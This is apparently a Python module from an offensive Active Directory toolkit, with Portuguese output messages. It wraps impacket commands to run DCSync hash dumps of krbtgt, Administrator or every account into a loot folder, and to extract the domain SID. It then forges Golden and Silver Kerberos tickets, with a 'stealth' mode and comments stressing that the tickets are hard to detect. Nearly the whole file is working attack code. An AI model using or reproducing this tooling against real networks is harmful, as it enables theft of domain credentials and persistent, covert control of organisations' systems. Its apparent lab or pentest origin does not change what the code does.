import re
import subprocess
from pathlib import Path
from rich.console import Console
from .opsec import print_phase_info

console = Console()


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


def dcsync(domain: str, dc: str, user: str, password: str | None,
           ntlm_hash: str | None, loot_dir: Path,
           mode: str, dry_run: bool = False) -> dict[str, str]:
    print_phase_info("dcsync", mode)
    hashes_dir = loot_dir / "hashes"
    hashes_dir.mkdir(parents=True, exist_ok=True)

    creds_arg = _build_creds_arg(domain, user, password, ntlm_hash)
    results: dict[str, str] = {}

    if mode == "stealth":
        for acct in ("krbtgt", "Administrator"):
            out = hashes_dir / acct
            cmd = ["impacket-secretsdump", creds_arg, "-dc-ip", dc,
                   "-just-dc-user", acct, "-outputfile", str(out)]
            rc, stdout, _ = _run(cmd, dry_run)
            nt = _extract_nt_from_output(stdout, acct)
            if nt:
                results[acct] = nt
                console.print(f"[green][+] {acct} NT: {nt}[/green]")
            elif not dry_run:
                console.print(f"[yellow][!] Não foi possível extrair hash de {acct}.[/yellow]")
    else:
        out = hashes_dir / "all_ntlm"
        cmd = ["impacket-secretsdump", creds_arg, "-dc-ip", dc,
               "-just-dc", "-outputfile", str(out)]
        rc, stdout, _ = _run(cmd, dry_run)
        results.update(_parse_ntlm_dump(hashes_dir / "all_ntlm.ntds"))
        console.print(f"[green][+] {len(results)} hashes extraídos → {out}.ntds[/green]")

    return results


def get_domain_sid(domain: str, dc: str, user: str, password: str | None,
                   ntlm_hash: str | None, dry_run: bool = False) -> str | None:
    creds_arg = _build_creds_arg(domain, user, password, ntlm_hash)
    cmd = ["impacket-lookupsid", creds_arg, "-domain-sids", "0"]
    rc, stdout, _ = _run(cmd, dry_run)
    if dry_run:
        return "S-1-5-21-DRY-RUN-0000-0000-0000"
    m = re.search(r"Domain SID[^\n]*?(S-1-5-21-\d+-\d+-\d+)", stdout)
    if m:
        sid = m.group(1)
        console.print(f"[green][+] Domain SID: {sid}[/green]")
        return sid
    # fallback — às vezes aparece só na linha do DC$
    m = re.search(r"(S-1-5-21-\d+-\d+-\d+)", stdout)
    if m:
        sid = m.group(1)
        console.print(f"[green][+] Domain SID (extraído): {sid}[/green]")
        return sid
    console.print("[red][-] Não foi possível extrair Domain SID.[/red]")
    return None


def create_golden_ticket(domain: str, krbtgt_hash: str, domain_sid: str,
                         loot_dir: Path, dry_run: bool = False) -> Path | None:
    tickets_dir = loot_dir / "tickets"
    tickets_dir.mkdir(parents=True, exist_ok=True)
    out = tickets_dir / "golden"

    cmd = [
        "impacket-ticketer",
        "-nthash", krbtgt_hash,
        "-domain-sid", domain_sid,
        "-domain", domain,
        "Administrator",
        "-o", str(out),
    ]
    rc, _, _ = _run(cmd, dry_run)

    ccache = Path(str(out) + ".ccache")
    if dry_run:
        console.print(f"[dim][dry-run] Golden Ticket → {ccache}[/dim]")
        return ccache

    if ccache.exists():
        console.print(f"[green][+] Golden Ticket → {ccache}[/green]")
        console.print(f"[cyan]    export KRB5CCNAME={ccache}[/cyan]")
        return ccache

    console.print("[red][-] Falha ao criar Golden Ticket.[/red]")
    return None


def create_silver_ticket(domain: str, dc: str,
                          service_hash: str, domain_sid: str,
                          spn: str, impersonate: str,
                          loot_dir: Path,
                          groups: str | None = None,
                          user_id: str | None = None,
                          dry_run: bool = False) -> Path | None:
    """
    Silver Ticket — forja ticket para serviço específico sem precisar do krbtgt.
    Requer: hash NTLM da service account (ex: mssqlsvc, http, cifs).
    Referência: signed.htb — Silver Ticket via hash do mssqlsvc para cifs/dc01.
    Vantagem sobre Golden: não requer krbtgt, não é replicado, difícil de detectar.
    """
    console.print(f"\n[red][*] Silver Ticket — SPN: {spn} | Impersonate: {impersonate}[/red]")
    console.print("[dim]    Silver Ticket: sem comunicação com DC durante uso.[/dim]")

    tickets_dir = loot_dir / "tickets"
    tickets_dir.mkdir(parents=True, exist_ok=True)
    spn_safe = spn.replace("/", "_").replace(".", "_")
    out = tickets_dir / f"silver_{spn_safe}"

    cmd = [
        "impacket-ticketer",
        "-nthash", service_hash,
        "-domain-sid", domain_sid,
        "-domain", domain,
        "-spn", spn,
        impersonate,
        "-o", str(out),
    ]
    if groups:
        cmd += ["-groups", groups]
    if user_id:
        cmd += ["-user-id", user_id]
    rc, _, _ = _run(cmd, dry_run)
    ccache = Path(str(out) + ".ccache")

    if dry_run:
        console.print(f"[dim][dry-run] Silver Ticket → {ccache}[/dim]")
        return ccache

    if ccache.exists():
        console.print(f"[green][+] Silver Ticket → {ccache}[/green]")
        console.print(f"[cyan]    export KRB5CCNAME={ccache}[/cyan]")
        return ccache

    console.print("[red][-] Falha ao criar Silver Ticket.[/red]")
    return None


def _build_creds_arg(domain: str, user: str, password: str | None, ntlm_hash: str | None) -> str:
    if password:
        return f"{domain}/{user}:{password}"
    return f"{domain}/{user}"


def _extract_nt_from_output(output: str, account: str) -> str | None:
    # secretsdump format: DOMAIN\user:RID:LM:NT:::
    pattern = re.compile(
        rf"(?i){re.escape(account)}:\d+:[0-9a-f]{{32}}:([0-9a-f]{{32}}):::", re.MULTILINE
    )
    m = pattern.search(output)
    return m.group(1) if m else None


def _parse_ntlm_dump(ntds_file: Path) -> dict[str, str]:
    results = {}
    if not ntds_file.exists():
        return results
    pattern = re.compile(r"^[^:]+\\([^:]+):\d+:[0-9a-f]{32}:([0-9a-f]{32}):::", re.MULTILINE)
    for m in pattern.finditer(ntds_file.read_text()):
        results[m.group(1)] = m.group(2)
    return results
